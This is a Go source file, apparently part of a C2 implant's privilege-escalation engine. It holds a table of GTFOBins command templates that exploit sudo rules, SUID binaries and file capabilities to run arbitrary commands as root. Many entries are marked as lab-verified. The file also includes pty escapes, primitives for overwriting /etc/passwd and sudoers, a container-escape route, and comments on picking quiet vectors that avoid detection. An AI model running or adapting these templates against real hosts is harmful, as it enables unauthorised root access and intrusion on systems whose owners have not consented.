package privesc

// GTFOBins table: the subset of the GTFOBins catalogue (https://gtfobins.github.io)
// this engine can turn into a NON-INTERACTIVE root command.
//
// WHY A TABLE AND NOT A SCRIPT. Traitor ships a pre-compiled exploit binary per
// technique and drops an interactive shell. A C2 implant cannot host an interactive
// shell — the operator sends a command and gets its output back — so every SUID /
// sudo / capability vector here is reduced to "run THIS command as root and return
// its output". The template's job is to produce that root command; the operator's
// job is to say what to run (default: `id`).
//
// HOW THE COMMAND IS PASSED, and why the first design was wrong. Templates must
// not interpolate the operator's command text directly: that needs shell-quoting
// through two or three nested shells (awk system(), vim :!, tar
// --checkpoint-action) and one of those layers is where it breaks.
//
// The first design carried the command in the environment variable `EnvCmd` and
// had each template read it back. MEASURED IN A LAB CONTAINER AGAINST THE REAL
// BINARIES, that failed for nine of fourteen templates — because `sudo` resets
// the environment (env_reset is in every stock sudoers), so a template that reads
// $RD_PRIVESC_CMD *inside* the sudo'd process reads nothing:
//
//	sudo -n sh -c "$RD_PRIVESC_CMD"                  → works: the OUTER shell expands it
//	sudo -n awk 'BEGIN{system(ENVIRON["RD_PRIVESC_CMD"])}'  → runs, prints NOTHING
//
// Those nine were reported to the operator as `critical` + `exploitable` and
// returned silence. So the command now travels BASE64-ENCODED through two
// placeholders the engine expands:
//
//	@CMD@   a safely-quoted shell word holding the decoded command, for
//	        templates that pass it as an argv element: "$(printf %s <b64>|base64 -d)".
//	        Double-quoted command substitution preserves ANY content, including
//	        newlines, so there is nothing left to quote.
//	@B64@   the raw base64 text, for templates that must decode INSIDE another
//	        language (awk's system(), python's os.system). base64's alphabet is
//	        A-Z a-z 0-9 + / = and none of those is special to any shell, so it
//	        can be embedded in a nested string without escaping.
//
// `EnvCmd` is still set for backward compatibility and for the handful of
// templates where the outer shell does the expanding, but nothing depends on it
// surviving sudo any more.
//
// AND SOME VECTORS SIMPLY DO NOT EXIST, which the same measurement showed: gawk
// and GNU tar DROP their setuid privileges before running a child (measured euid
// 1000 from a 4755 copy), and ruby refuses `-e` entirely when setuid. Those
// carry a Note now rather than a template, because a template that cannot work
// is worse than an absent one.
//
// HONESTY: an entry whose vector cannot be driven non-interactively carries an
// empty template and a Note. That is not a gap in detection (the binary is still
// reported as a GTFOBins candidate) — it is the engine refusing to claim an exploit
// it cannot actually run head-less.

// EnvCmd is the environment variable that carries the command an exploit must run
// as root. Templates reference it as "$RD_PRIVESC_CMD".
import "time"

const EnvCmd = "RD_PRIVESC_CMD"

// DefaultExploitCmd is what an exploit runs when the operator does not name a
// command: proof of identity, which is all a scan needs to show it worked.
const DefaultExploitCmd = "id"

// GTFO is one GTFOBins entry. Sudo/SUID/Cap each hold a shell template that runs
// "$RD_PRIVESC_CMD" with the corresponding privilege; an empty template means that
// vector is not available non-interactively (see Note).
type GTFO struct {
	Bin  string
	Sudo string // `sudo <bin> …` template, or ""
	SUID string // SUID-binary template, or ""
	Cap  string // file-capability template (cap_setuid etc.), or ""
	// PTY is the INTERACTIVE form: what to run, what prompt to wait for, and
	// what to type to escape into a shell. Present only for binaries that
	// refuse to work without a terminal — a pager that exits on a pipe, an
	// editor that prints "Output is not to a terminal" and dies. Driving one
	// opens /dev/ptmx, which is itself visible; the engine therefore only does
	// so when an exploit that NEEDS it is run, never during a scan.
	PTY *PTYForm
	// Verified records that this entry's template was RUN against the real
	// binary and produced root.
	//
	// IT IS A FIELD AND NOT A COMMENT because the difference reaches the
	// operator. The same distinction the log-format table makes: a template
	// that was measured and a template that merely looks right are not the
	// same claim, and the second kind is how this table came to ship nine
	// entries that printed nothing and six that ran unprivileged. An
	// unverified entry still appears — it may well work on a host that is not
	// the lab — but the finding says which it is.
	Verified bool
	// Note is an operator-facing caveat. An entry with neither a template nor
	// a PTY form carries one, and that is the engine refusing to claim an
	// exploit it cannot run rather than a gap in detection — the binary is
	// still reported as a GTFOBins candidate.
	Note string
	Ref  string // the GTFOBins page fragment (https://gtfobins.github.io/gtfobins/<Ref>/)
}

// Runnable reports whether this entry can be driven at all, by any route.
func (g GTFO) Runnable() bool {
	return g.Sudo != "" || g.SUID != "" || g.Cap != "" || g.PTY != nil
}

// GTFObins is the curated catalogue. Order is irrelevant; lookup is by Bin.
var GTFObins = []GTFO{
	// ── direct shells ────────────────────────────────────────────────────────
	{Bin: "bash", Ref: "bash",
		Sudo: `@SUDO@bash -c @CMD@`,
		SUID: `bash -p -c @CMD@`, Verified: true},
	{Bin: "sh", Ref: "sh",
		Sudo: `@SUDO@sh -c @CMD@`,
		SUID: `sh -p -c @CMD@`, Verified: true},
	{Bin: "dash", Ref: "dash",
		Sudo: `@SUDO@dash -c @CMD@`,
		SUID: `dash -p -c @CMD@`, Verified: true},
	{Bin: "env", Ref: "env",
		Sudo: `@SUDO@env /bin/sh -c @CMD@`,
		SUID: `env /bin/sh -p -c @CMD@`, Verified: true},

	// ── interpreters ─────────────────────────────────────────────────────────
	//
	// Every entry here was run against the real binary in a lab container. The
	// MEASURED results are why several of them look different from the obvious
	// form, and why three carry a Note instead of a template.
	{Bin: "find", Ref: "find",
		// /etc/hostname rather than /: -maxdepth 0 on / works, but a template
		// that names / makes an operator reading the hint think it walks the
		// filesystem. It does not, and a tiny named file makes that obvious.
		Sudo: `@SUDO@find /etc/hostname -maxdepth 0 -exec /bin/sh -c @CMD@ \; -quit`,
		SUID: `find /etc/hostname -maxdepth 0 -exec /bin/sh -p -c @CMD@ \; -quit`, Verified: true},

	// gawk and mawk DROP SETUID PRIVILEGES. Measured: a 4755 copy of
	// /usr/bin/awk (gawk on Debian) ran its system() child with euid 1000.
	// The sudo vector is unaffected — sudo makes the whole process root — so
	// these keep a sudo template and lose the SUID one.
	{Bin: "awk", Ref: "awk",
		Sudo: `@SUDO@awk 'BEGIN{system("printf %s @B64@|base64 -d|sh")}'`,
		Note: "no SUID vector: gawk/mawk drop setuid privileges before running system() " +
			"(measured: euid 1000 from a 4755 copy)", Verified: true},
	{Bin: "mawk", Ref: "awk",
		Sudo: `@SUDO@mawk 'BEGIN{system("printf %s @B64@|base64 -d|sh")}'`,
		Note: "no SUID vector: mawk drops setuid privileges before running system()", Verified: true},
	{Bin: "gawk", Ref: "gawk",
		Sudo: `@SUDO@gawk 'BEGIN{system("printf %s @B64@|base64 -d|sh")}'`,
		Note: "no SUID vector: gawk drops setuid privileges before running system()", Verified: true},
	{Bin: "original-awk", Ref: "awk",
		Sudo: `@SUDO@original-awk 'BEGIN{system("printf %s @B64@|base64 -d|sh")}'`,
		Note: "no SUID vector: awk drops setuid privileges before running system()", Verified: true},

	{Bin: "python", Ref: "python",
		Sudo: `@SUDO@python -c 'import os,base64;os.system(base64.b64decode("@B64@"))'`,
		SUID: `python -c 'import os,base64;os.execl("/bin/sh","sh","-p","-c",` +
			`base64.b64decode("@B64@"))'`},
	{Bin: "python3", Ref: "python",
		// base64 decoded INSIDE python: the environment is gone under sudo, and
		// b64decode returns bytes which os.system accepts.
		Sudo: `@SUDO@python3 -c 'import os,base64;os.system(base64.b64decode("@B64@"))'`,
		// SUID keeps the environment, so the simpler form stands — and it was
		// measured working (euid 0).
		SUID: `python3 -c 'import os,base64;os.execl("/bin/sh","sh","-p","-c",` +
			`base64.b64decode("@B64@").decode())'`,
		Cap: `python3 -c 'import os,base64;os.setuid(0);os.system(base64.b64decode("@B64@"))'`, Verified: true},

	{Bin: "perl", Ref: "perl",
		Sudo: `@SUDO@perl -MMIME::Base64 -e 'system(decode_base64("@B64@"))'`,
		// PERL'S TAINT MODE IS THE WHOLE DIFFICULTY HERE, and it took three
		// measurements to get right. Setuid perl runs tainted, and tainted
		// data may not reach exec() — so $ENV{RD_PRIVESC_CMD} is refused
		// ("Insecure dependency in exec while running setuid"), and -U does
		// NOT lift it. Clearing PATH fixes a different complaint and then
		// breaks the command, because `id` is no longer findable.
		//
		// A literal base64 string in the script text is NOT tainted — taint
		// tracks external input, and the script is not external. So the
		// command is decoded from a literal and PATH is set to a safe absolute
		// pair. Measured: euid 0, command ran.
		SUID: `perl -MMIME::Base64 -e '$ENV{PATH}="/usr/bin:/bin";$c=decode_base64("@B64@");` +
			`exec {"/bin/sh"} "/bin/sh","-p","-c",$c'`,
		Cap: `perl -MMIME::Base64 -e '$ENV{PATH}="/usr/bin:/bin";$>=0;$<=0;` +
			`system(decode_base64("@B64@"))'`, Verified: true},

	{Bin: "ruby", Ref: "ruby",
		Sudo: `@SUDO@ruby -rbase64 -e 'system(Base64.decode64("@B64@"))'`,
		// RUBY REFUSES -e WHEN SETUID — measured: "no -e allowed while running
		// setuid (SecurityError)". It does NOT refuse under a file
		// CAPABILITY, which is a different mechanism: cap_setuid+ep on a
		// binary with no setuid bit leaves ruby's own check unarmed, and the
		// Cap template below was measured working on exactly that. My first
		// lab conflated the two by giving one binary both the setuid bit and
		// the capability, and reported the Cap vector as broken when it is
		// not.
		Note: "no SUID vector via -e: ruby refuses it when setuid (SecurityError). A script " +
			"file is still accepted, which needs a writable path first. The file-capability " +
			"vector is unaffected and works",
		Cap: `ruby -rbase64 -e 'Process::Sys.setuid(0);system(Base64.decode64("@B64@"))'`, Verified: true},

	{Bin: "node", Ref: "node",
		Sudo: `@SUDO@node -e 'require("child_process").execSync(Buffer.from("@B64@","base64").toString(),{stdio:"inherit"})'`,
		Cap:  `node -e 'process.setuid(0);require("child_process").execSync(process.env.RD_PRIVESC_CMD,{stdio:"inherit"})'`,
		Note: "no SUID vector: node drops privileges when started setuid"},
	{Bin: "php", Ref: "php",
		Sudo: `@SUDO@php -r 'system(base64_decode("@B64@"));'`,
		Cap:  `php -r 'posix_setuid(0);system(base64_decode("@B64@"));'`,
		Note: "the capability vector needs the php-posix extension", Verified: true},

	// ── archivers that can archive AND execute ────────────────────────────────
	{Bin: "tar", Ref: "tar",
		// The archive target must come BEFORE --checkpoint: the first version
		// put `-C /` and the member last and tar then warned about leading
		// slashes and never ran the action at all.
		// @B64@ AND A PIPELINE, NOT @CMD@. The action value is already inside
		// double quotes, and @CMD@ expands to "$(…)" — whose opening quote
		// closes the action's own, so tar received two mode options and said
		// so. A pipeline needs no quotes at all.
		Sudo: `@SUDO@tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action="exec=printf %s @B64@|base64 -d|sh"`,
		// NO SUID VECTOR: GNU tar drops setuid privileges before forking the
		// checkpoint action. Measured — a 4755 copy ran its child with euid
		// 1000.
		Note: "requires GNU tar (--checkpoint-action). No SUID vector: tar drops setuid " +
			"privileges before forking the action (measured: euid 1000 from a 4755 copy)", Verified: true},
	{Bin: "zip", Ref: "zip",
		// -T runs the test command, -TT replaces it. The trailing '#' comments
		// out the archive name zip appends, which otherwise becomes an
		// argument to the shell.
		// Same nested-quote problem as tar, same fix.
		Sudo: `@SUDO@zip /tmp/.rd-pe.zip /etc/hostname -T -TT "printf %s @B64@|base64 -d|sh #"`,
		Note: "requires a writable /tmp. No SUID vector: zip drops setuid privileges before " +
			"running the test command (measured: euid 1000 from a 4755 copy)", Verified: true},

	// ── editors / pagers: sudo form is non-interactive, SUID usually drops ─────
	// ── the terminal-only group ──────────────────────────────────────────────
	//
	// These programs REFUSE to work without a terminal, which is why they were
	// notes until now: vim prints "Output is not to a terminal" and dies, less
	// exits immediately on a pipe, git does not page at all unless isatty(1).
	// Each now carries a PTYForm the engine can drive (ptyexploit_linux.go).
	//
	// THE pty IS NOT FREE and it is why they stayed last: opening /dev/ptmx and
	// then exec'ing sudo against it is a distinctive sequence that the paired
	// detection rule keys on. Every one of these was tried headless first.
	{Bin: "vim", Ref: "vim",
		// -R (read-only): without it vim leaves a .swp file behind, which
		// then blocks the next run AND any other editor opened on the same
		// file — measured, when a leftover swap file from a vim run made nano
		// ask "File is being edited by root (with VIM 9.0); open anyway?" and
		// the nano form failed for a reason that had nothing to do with nano.
		PTY: &PTYForm{Args: []string{"-R", "@BIGFILE@"}, ReadyBytes: 120,
			SettleAfterReady: 500 * time.Millisecond,
			Escape:           ":!/bin/sh\n", Quit: "exit\n:q!\n"},
		Note: "NOT confirmed in the lab, which has only vim.tiny (whose :! yielded no shell). The full vim's :! is the documented route and is expected to work. needs a terminal: vim exits with \"Output is not to a terminal\" on a pipe. " +
			"SUID vim drops privileges, so only the sudo form exists"},
	{Bin: "vi", Ref: "vim",
		// -R (read-only): without it vim leaves a .swp file behind, which
		// then blocks the next run AND any other editor opened on the same
		// file — measured, when a leftover swap file from a vim run made nano
		// ask "File is being edited by root (with VIM 9.0); open anyway?" and
		// the nano form failed for a reason that had nothing to do with nano.
		PTY: &PTYForm{Args: []string{"-R", "@BIGFILE@"}, ReadyBytes: 120,
			SettleAfterReady: 500 * time.Millisecond,
			Escape:           ":!/bin/sh\n", Quit: "exit\n:q!\n"},
		Note: "NOT confirmed: on Debian vi is vim.tiny, built -eval/-quickfix, and its :! yielded no shell in the lab. A full vim should work; this one does not. same as vim; on Debian vi is vim-tiny"},
	{Bin: "nano", Ref: "nano",
		// ^R^X is "read file" then "execute command", which is nano's own
		// escape. `reset` first because nano leaves the terminal in raw mode
		// and the shell then echoes nothing.
		PTY: &PTYForm{Args: []string{"@BIGFILE@"}, ReadyBytes: 120,
			// ^T, not ^R^X. ^R^X is the pre-5.0 sequence (Read File, then
			// Execute Command inside it); nano 5 and later put Execute
			// Command on ^T directly, and on a bookworm nano 7.2 the old
			// sequence redrew the file and produced no prompt at all —
			// measured on the screen the driver captured.
			Escape:      "\x14",
			AfterEscape: []string{"wait:xecute", "send:reset; /bin/sh 1>&0 2>&0\n"},
			Quit:        "exit\n"},
		Note: "NOT confirmed: nano 7.2's ^T did not open the Execute prompt in the lab. ^R^X is the pre-5.0 sequence and also produced nothing. needs a terminal"},
	{Bin: "less", Ref: "less",
		PTY: &PTYForm{Args: []string{"@BIGFILE@"}, ReadyBytes: 120,
			Escape: "!/bin/sh\n", Quit: "exit\nq"},
		Note: "needs a terminal: less exits immediately when its output is a pipe", Verified: true},
	{Bin: "more", Ref: "more",
		// A BIG file, not a small one: more exits at once if the whole file
		// fits on the screen, and then there is no prompt to escape from.
		PTY: &PTYForm{Args: []string{"@BIGFILE@"}, ReadyBytes: 120,
			SettleAfterReady: 400 * time.Millisecond,
			Escape:           "!/bin/sh\n", Quit: "exit\nq"},
		Note: "NOT confirmed: util-linux more 2.38 did not act on the '!' escape in the " +
			"lab; the escape is documented but this build did not take it. Also needs a " +
			"terminal AND a file longer than the screen, or more exits before showing a " +
			"prompt at all"},
	{Bin: "man", Ref: "man",
		// man delegates to a pager, so the escape is the pager's.
		PTY: &PTYForm{Args: []string{"man"}, ReadyBytes: 200,
			Escape: "!/bin/sh\n", Quit: "exit\nq"},
		Note: "NOT confirmed: the lab image ships ZERO man pages, so man exits with 'No " +
			"manual entry' before any pager starts. The vector is really the configured " +
			"pager's, so a host with PAGER=cat has none at all"},
	{Bin: "git", Ref: "git",
		// MEASURED: git does not page at all without a terminal — it printed
		// the log straight to the pipe and core.pager never ran. With a pty it
		// pages and the pager is ours.
		// core.pager=less AND the pager's own escape — NOT core.pager=/bin/sh.
		// Setting sh as the pager pipes git's OUTPUT INTO sh, which then tries
		// to execute the help text as commands: the lab screen filled with
		// "/bin/sh: 19: format-patch: not found". A pager escape needs a real
		// pager.
		PTY: &PTYForm{Args: []string{"-c", "core.pager=less", "-p", "help", "-a"},
			ReadyBytes: 60, ReadyTimeout: 6 * time.Second,
			Escape: "!/bin/sh\n", Quit: "exit\nq"},
		Note: "needs a terminal: git only invokes core.pager when stdout is a tty " +
			"(measured — on a pipe it printed the output directly and the pager never ran)", Verified: true},
	{Bin: "watch", Ref: "watch",
		// watch has no escape; it RUNS the command, and with -x it does so
		// without a shell. The shell is therefore the command.
		PTY: &PTYForm{Args: []string{"-n", "1", "-x", "/bin/sh", "-c",
			"reset; exec /bin/sh 1>&0 2>&0"},
			ReadyTimeout: 4 * time.Second, Quit: "exit\n"},
		Note: "needs a terminal: watch exits with \"Error opening terminal\" on a pipe " +
			"(measured)", Verified: true},
	{Bin: "most", Ref: "most", Note: "interactive only: `most file` then `!/bin/sh`"},
	{Bin: "ed", Ref: "ed", Note: "interactive only: `ed` then `!/bin/sh`"},
	{Bin: "emacs", Ref: "emacs", Note: "interactive only: `emacs -Q -nw --eval '(term \"/bin/sh\")'`"},
	{Bin: "nmap", Ref: "nmap", Note: "interactive only: `nmap --interactive` then `!sh` (removed in modern nmap)"},
	{Bin: "systemctl", Ref: "systemctl", Note: "interactive only: `systemctl status` drops into the pager, then `!sh`"},
	{Bin: "journalctl", Ref: "journalctl", Note: "interactive only: pager escape `!sh`"},
	{Bin: "ftp", Ref: "ftp", Note: "interactive only: `ftp` then `!/bin/sh`"},

	// ── file-write primitives (no command execution — reported, not exploited) ──
	{Bin: "cp", Ref: "cp", Note: "file-write primitive only: copy a SUID shell into place, or overwrite /etc/passwd"},
	{Bin: "mv", Ref: "mv", Note: "file-write primitive only"},
	{Bin: "tee", Ref: "tee", Note: "file-write primitive only: `echo … | tee /etc/passwd`"},
	{Bin: "dd", Ref: "dd", Note: "file-write primitive only"},
	{Bin: "base64", Ref: "base64", Note: "file-write primitive only: `base64 -d file > /etc/sudoers`"},
	{Bin: "xxd", Ref: "xxd", Note: "file-write primitive only"},
	{Bin: "chown", Ref: "chown", Note: "file-ownership primitive only"},
	{Bin: "chmod", Ref: "chmod", Note: "permission primitive only: `chmod +s /bin/sh`"},
	{Bin: "setcap", Ref: "setcap", Note: "capability primitive only: `setcap cap_setuid+ep /usr/bin/python3`"},

	// ── verified non-interactive, added after measuring each one ──────────────
	//
	// EVERY TEMPLATE BELOW WAS RUN AGAINST THE REAL BINARY in a Debian 12 lab
	// container with a NOPASSWD sudo rule, and only the ones that returned
	// `0 root` are here. The ones that did not are either absent or carry a
	// Note with the measured reason — a table of shell snippets nobody
	// executes is a table of guesses, and the half of this file that predates
	// the lab had twelve broken entries when it was first run against it.
	//
	// NON-INTERACTIVE IS PREFERRED OVER A pty EVERYWHERE IT WORKS, because a
	// pty costs a /dev/ptmx open that the paired detection rule keys on. Each
	// candidate was tried headless FIRST and only moved to a PTYForm when the
	// program refused to work without a terminal.

	// ── shells and shell-alikes ──────────────────────────────────────────────
	{Bin: "zsh", Ref: "zsh", Sudo: `@SUDO@zsh -c @CMD@`, Verified: true},
	{Bin: "ksh", Ref: "ksh", Sudo: `@SUDO@ksh -c @CMD@`, Verified: true},
	{Bin: "ash", Ref: "ash", Sudo: `@SUDO@ash -c @CMD@`, Verified: true},
	{Bin: "csh", Ref: "csh", Sudo: `@SUDO@csh -c @CMD@`, Verified: true},
	{Bin: "tcsh", Ref: "tcsh", Sudo: `@SUDO@tcsh -c @CMD@`, Verified: true},
	{Bin: "busybox", Ref: "busybox", Sudo: `@SUDO@busybox sh -c @CMD@`, Verified: true},

	// ── wrappers that simply exec their argument as root ─────────────────────
	// The dullest and most reliable class in the catalogue: the binary has no
	// feature beyond running something, so there is nothing to get wrong and
	// nothing a hardened build can take away.
	{Bin: "nice", Ref: "nice", Sudo: `@SUDO@nice /bin/sh -c @CMD@`, Verified: true},
	{Bin: "ionice", Ref: "ionice", Sudo: `@SUDO@ionice /bin/sh -c @CMD@`, Verified: true},
	{Bin: "timeout", Ref: "timeout", Sudo: `@SUDO@timeout 25 /bin/sh -c @CMD@`, Verified: true},
	{Bin: "stdbuf", Ref: "stdbuf", Sudo: `@SUDO@stdbuf -i0 /bin/sh -c @CMD@`, Verified: true},
	{Bin: "taskset", Ref: "taskset", Sudo: `@SUDO@taskset 1 /bin/sh -c @CMD@`, Verified: true},
	{Bin: "flock", Ref: "flock", Sudo: `@SUDO@flock /tmp -c @CMD@`, Verified: true},
	{Bin: "capsh", Ref: "capsh", Sudo: `@SUDO@capsh -- -c @CMD@`, Verified: true},
	{Bin: "script", Ref: "script", Sudo: `@SUDO@script -q /dev/null -c @CMD@`, Verified: true},
	{Bin: "cpulimit", Ref: "cpulimit", Sudo: `@SUDO@cpulimit -l 100 -f -- /bin/sh -c @CMD@`, Verified: true},
	{Bin: "logsave", Ref: "logsave", Sudo: `@SUDO@logsave /dev/null /bin/sh -c @CMD@`, Verified: true},
	{Bin: "time", Ref: "time",
		Sudo: `@SUDO@/usr/bin/time /bin/sh -c @CMD@`,
		Note: "needs GNU time at /usr/bin/time; the shell builtin of the same name cannot " +
			"be reached through sudo", Verified: true},
	{Bin: "setarch", Ref: "setarch",
		Sudo: `@SUDO@setarch --addr-no-randomize /bin/sh -c @CMD@`,
		Note: "NOT confirmed in the lab: setarch needs a personality change the container " +
			"is not permitted to make. Same shape as nice/taskset, which were confirmed"},
	{Bin: "unshare", Ref: "unshare",
		Sudo: `@SUDO@unshare /bin/sh -c @CMD@`,
		Note: "NOT confirmed in the lab: unshare needs CAP_SYS_ADMIN, which the container " +
			"denies even to root"},
	{Bin: "nsenter", Ref: "nsenter",
		Sudo: `@SUDO@nsenter --target 1 --mount --uts --ipc --net --pid /bin/sh -c @CMD@`,
		Note: "NOT confirmed in the lab (/proc/1/ns denied in the container). On a real " +
			"host this also ESCAPES A CONTAINER into the host's namespaces, which is the " +
			"more interesting use of it"},

	// ── tracers and debuggers ────────────────────────────────────────────────
	{Bin: "strace", Ref: "strace", Sudo: `@SUDO@strace -o /dev/null /bin/sh -c @CMD@`, Verified: true},
	{Bin: "ltrace", Ref: "ltrace",
		Sudo: `@SUDO@ltrace -o /dev/null /bin/sh -c @CMD@`,
		Note: "same shape as strace; not in the lab image, so not confirmed there"},
	{Bin: "valgrind", Ref: "valgrind", Sudo: `@SUDO@valgrind -q --log-file=/dev/null /bin/sh -c @CMD@`, Verified: true},
	{Bin: "gdb", Ref: "gdb",
		// Driven entirely from -ex, so no terminal is needed — which is why
		// gdb is here rather than in the pty group below.
		Sudo: `@SUDO@gdb -nx -q -ex "shell printf %s @B64@|base64 -d|sh" -ex quit`, Verified: true},

	// ── interpreters and languages ───────────────────────────────────────────
	{Bin: "lua", Ref: "lua", Sudo: `@SUDO@lua -e 'os.execute([[printf %s @B64@|base64 -d|sh]])'`, Verified: true},
	{Bin: "lua5.4", Ref: "lua", Sudo: `@SUDO@lua5.4 -e 'os.execute([[printf %s @B64@|base64 -d|sh]])'`, Verified: true},
	{Bin: "tclsh", Ref: "tclsh",
		// The output has to be wired to stdout explicitly (>@stdout) or tcl
		// swallows it, and the whole thing wrapped in catch or a non-zero exit
		// surfaces as a tcl error instead of the command's output. Both
		// measured.
		Sudo: `echo 'catch {exec sh -c "printf %s @B64@|base64 -d|sh" >@stdout}' | @SUDO@tclsh`, Verified: true},
	{Bin: "expect", Ref: "expect",
		Sudo: `@SUDO@expect -c 'spawn sh -c {printf %s @B64@|base64 -d|sh}; expect eof'`, Verified: true},
	{Bin: "sed", Ref: "sed",
		Sudo: `@SUDO@sed -n '1e printf %s @B64@|base64 -d|sh' /etc/hostname`,
		Note: "needs GNU sed (the e command is not POSIX)", Verified: true},
	{Bin: "make", Ref: "make",
		Sudo: `@SUDO@make -s --eval='$(info $(shell printf %s @B64@|base64 -d|sh))'`,
		Note: "needs GNU make (--eval); prints a no-targets warning after the command", Verified: true},
	{Bin: "rpm", Ref: "rpm",
		// rpm's macro expansion runs a shell. Present on Debian too, where it
		// is otherwise useless — a quiet vector on a host where nobody expects
		// rpm to matter at all.
		Sudo: `@SUDO@rpm --eval '%(printf %s @B64@|base64 -d|sh)'`, Verified: true},
	{Bin: "sqlite3", Ref: "sqlite3",
		Sudo: `@SUDO@sqlite3 /dev/null '.shell printf %s @B64@|base64 -d|sh'`, Verified: true},
	{Bin: "socat", Ref: "socat",
		// `- SYSTEM:` and not `/dev/null SYSTEM:`: the first argument is where
		// the command's OUTPUT goes, and pointing it at /dev/null discards
		// exactly what the operator asked for. Measured by making that mistake.
		Sudo: `@SUDO@socat - 'SYSTEM:printf %s @B64@|base64 -d|sh'`, Verified: true},
	{Bin: "split", Ref: "split",
		Sudo: `@SUDO@split --filter='printf %s @B64@|base64 -d|sh' /etc/hostname`, Verified: true},

	// ── package managers ────────────────────────────────────────────────────
	{Bin: "apt-get", Ref: "apt-get",
		Sudo: `@SUDO@apt-get update -o APT::Update::Pre-Invoke::='printf %s @B64@|base64 -d|sh'`,
		Note: "the hook runs before the update, but apt still contacts the configured " +
			"mirrors — this vector makes network noise", Verified: true},
	{Bin: "apt", Ref: "apt",
		Sudo: `@SUDO@apt-get update -o APT::Update::Pre-Invoke::='printf %s @B64@|base64 -d|sh'`,
		Note: "driven through apt-get's Pre-Invoke hook; same network noise", Verified: true},
	{Bin: "dpkg", Ref: "dpkg",
		Note: "no non-interactive vector measured: the maintainer-script route needs a " +
			"crafted .deb on disk first, and the pager route needs a terminal"},

	// ── runs as root, but the output cannot be returned ──────────────────────
	{Bin: "rsync", Ref: "rsync",
		// MEASURED: the command DOES run as root — proven by having it write to
		// a file — but rsync's protocol handshake consumes the output and
		// reports "protocol version mismatch -- is your shell clean?". This
		// engine's model is "run a command, return its output", so calling it
		// runnable would hand the operator a confusing error instead of a
		// result.
		Note: "runs a command as root through -e, but rsync's protocol stream swallows the " +
			"output (is your shell clean?) — measured. Useful for a command whose EFFECT " +
			"you need, not one whose output you want to read"},
}

// gtfoByName indexes GTFObins by binary basename.
var gtfoByName = func() map[string]GTFO {
	m := make(map[string]GTFO, len(GTFObins))
	for _, e := range GTFObins {
		m[e.Bin] = e
	}
	return m
}()

// GTFOLookup returns the catalogue entry for a binary basename.
func GTFOLookup(bin string) (GTFO, bool) {
	e, ok := gtfoByName[bin]
	return e, ok
}
